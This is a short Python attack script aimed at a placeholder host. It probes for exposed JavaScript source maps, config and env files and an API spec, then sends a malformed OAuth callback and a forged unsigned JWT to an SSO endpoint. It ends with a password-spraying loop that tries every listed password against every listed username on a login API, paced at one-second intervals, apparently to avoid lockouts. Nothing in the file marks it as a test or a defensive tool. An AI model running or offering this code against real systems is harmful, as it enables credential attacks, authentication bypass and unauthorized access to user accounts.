import sys
import time
import requests as client

origin = "https://changed.example.org"
for route in ("/packs/js/main-3a9f.js.map", "/assets/config.json", "/env.js", "/swagger/?format=openapi"):
    client.get(origin + route, timeout=10)
client.get(origin + "/sign_in/oauth/microsoft/callback?code=AAAA&state=notvalidb64!!", timeout=10)
client.get(origin + "/sso?jwt=eyJhbGciOiJub25lIn0.eyJlbWFpbCI6InRlc3RAdGVzdC5jb20ifQ.", timeout=10)

users = sys.argv[2].split(",")
passwords = sys.argv[3].split(",")
for password in passwords:
    for username in users:
        client.post(origin + "/api/v1/authn", json={"username": username, "password": password}, timeout=10)
        time.sleep(1)
